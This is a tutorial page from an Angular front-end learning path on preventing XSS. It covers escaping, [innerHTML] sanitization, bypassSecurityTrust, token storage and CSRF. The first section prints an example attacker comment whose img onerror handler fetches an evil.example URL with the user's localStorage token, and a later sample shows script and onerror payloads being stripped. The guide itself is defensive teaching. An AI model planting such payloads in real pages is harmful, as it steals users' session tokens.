# XSS, `[innerHTML]` and front-end security

> 📖 **Official docs:** [Security](https://angular.dev/best-practices/security) · [DomSanitizer](https://angular.dev/api/platform-browser/DomSanitizer) · [HttpClient XSRF](https://angular.dev/best-practices/security#httpclient-xsrf-csrf-security)

Step 7 of the learning path. What happens when you show text that **someone else** typed, what Angular already protects, and the few ways to break that protection.

Demo page: `/security/xss`.

---

## 1. What is XSS?

**Cross-Site Scripting**: an attacker saves text (a comment, a username) that your app later shows as **code** in another user's browser. The script runs as that user: it can read the token in `localStorage` and send it away.

```html
<!-- the "comment" an attacker saves -->
<img src="x" onerror="fetch('https://evil.example/?t=' + localStorage.getItem('token'))" />
```

---

## 2. Three ways to show user text

| Syntax                                               | What happens                             | Use it                           |
| ---------------------------------------------------- | ---------------------------------------- | -------------------------------- |
| `{{ text }}`                                         | **escaped**: tags shown as text          | 99% of the time                  |
| `[innerHTML]="html"`                                 | parsed as HTML, **sanitized** by Angular | rich text you must format        |
| `[innerHTML]="sanitizer.bypassSecurityTrustHtml(x)"` | **no protection**                        | only for constants **you** wrote |

### `{{ }}`: escaped

```html
<p>{{ comment().text }}</p>
<!-- browser gets: <p>&lt;b&gt;bold&lt;/b&gt;</p> → you see "<b>bold</b>" -->
```

### `[innerHTML]`: sanitized

```html
<div [innerHTML]="article().body"></div>
```

In: `<img src=x onerror="alert('hacked')"> <b>bold</b> <script>alert(1)</script>`
Out: `<img src="x"> <b>bold</b>` + a console warning.

| Kept                                                    | Removed                                                   |
| ------------------------------------------------------- | --------------------------------------------------------- |
| `<b>`, `<i>`, `<p>`, `<a href>`, `<ul>`, `<img src>`... | `<script>`, `<iframe>`, `<style>`, `<form>`, `<input>`... |
| `class`, `title`, `alt`, `href` (safe URLs)             | `on*` attributes (`onerror`, `onclick`), `style="..."`    |

To clean HTML in TypeScript (same rules):

```ts
const clean = inject(DomSanitizer).sanitize(SecurityContext.HTML, userHtml) ?? '';
```

### `bypassSecurityTrust*`: the sanitizer is off

```ts
// ✅ a constant from your code
protected readonly badge = this._sanitizer.bypassSecurityTrustHtml('<span style="color: red">new</span>');

// ❌ NEVER: user input, API data, URL params
protected readonly bio = computed(() => this._sanitizer.bypassSecurityTrustHtml(this.user().bio));
```

The demo only bypasses a hard-coded constant, behind a toggle that is off by default.

---

## 3. Other contexts

| Binding                                    | Angular does                                                                          |
| ------------------------------------------ | ------------------------------------------------------------------------------------- |
| `[href]`, `[src]`                          | `javascript:...` → `unsafe:javascript:...` (the link does nothing)                    |
| `<iframe [src]>`                           | refuses any string: needs `bypassSecurityTrustResourceUrl` (constant URLs only)       |
| `[style]`, `[style.color]`                 | nothing: modern browsers don't run JS from CSS. Still don't accept raw CSS from users |
| `elementRef.nativeElement.innerHTML = ...` | **nothing**: you skipped Angular. Don't.                                              |

```ts
// ❌ html built by hand, no sanitizer
this._el.nativeElement.innerHTML = '<p>' + comment.text + '</p>';
```

```html
<!-- ✅ -->
<p>{{ comment().text }}</p>
```

Same for `document.write`, `eval`, `new Function`, `setTimeout('string')`: never with user data.

---

## 4. Where to store the token?

|                        | `localStorage` (this project)               | `httpOnly` cookie                                              |
| ---------------------- | ------------------------------------------- | -------------------------------------------------------------- |
| JavaScript can read it | yes: an XSS can steal it                    | no (an XSS can still send requests from the page)              |
| Sent how               | by you: interceptor, `Authorization` header | by the browser, automatically                                  |
| CSRF protection needed | no                                          | yes                                                            |
| Setup                  | simple, any API                             | the server sets the cookie; same site or CORS with credentials |

Both are used in real apps. In both cases **preventing XSS** is the real protection. See [TOKEN.md](../token/TOKEN.md).

---

## 5. Checklist

- **No secrets in `environment.ts`**: it is in the JS bundle, readable in DevTools. Secret keys stay on the server.
- **Validate on the server.** Angular validators are UX; anyone can call your API with `curl` or Postman.
- **CSRF** (only with cookie auth): `HttpClient` reads the `XSRF-TOKEN` cookie and sends it as the `X-XSRF-TOKEN` header on POST/PUT/PATCH/DELETE to your own origin. The server must set the cookie and check the header. Names can be changed with `withXsrfConfiguration({ cookieName, headerName })`.
- **Dependencies**: `npm audit`, `ng update` regularly.
- **Code review red flags**: `bypassSecurityTrust`, `nativeElement.innerHTML`, `eval`, HTML built with `+`.

---

## Gotchas

- The console warning about sanitizing is **normal** with user HTML: don't silence it with a bypass.
- `[innerHTML]` is plain HTML, **not** an Angular template: `(click)`, `{{ }}`, components, pipes inside it don't work.
- Component CSS doesn't reach `[innerHTML]` content (view encapsulation): use a global class.
- Seeing `<b>` literally on screen = `{{ }}` escaping is doing its job. Use `[innerHTML]` if you really need the formatting.

---

## 🐛 Troubleshooting

### `WARNING: sanitizing HTML stripped some content, see https://angular.dev/best-practices/security#xss`

`[innerHTML]` removed something (an `on*` attribute, a `<script>`, a `style`). Expected for user content. If the HTML is a constant you wrote, change it to use classes instead of `style`, or (last resort) bypass **that constant**.

### My link's `href` is `unsafe:javascript:...`

Angular blocked a `javascript:` URL in `[href]`. Use a `(click)` handler for actions, and a real `http(s)` URL for links.

### My `<iframe>` / `<style>` / `style="..."` disappeared

The sanitizer strips them from `[innerHTML]`. Put the iframe or styles in the component template, use CSS classes, or for an iframe with a constant URL use `[src]="sanitizer.bypassSecurityTrustResourceUrl(constUrl)"`.

### `NG0904: unsafe value used in a resource URL context`

`<iframe [src]="url">` with a plain string. Same fix as above, only for URLs you control (for example a whitelist of video ids).

### `(click)` inside `[innerHTML]` does nothing

It isn't compiled. Render the content with `@for` / components instead, or listen on the parent element.

---

**Next step:** [Dark mode](../../08-polish/dark-mode/THEME.md)
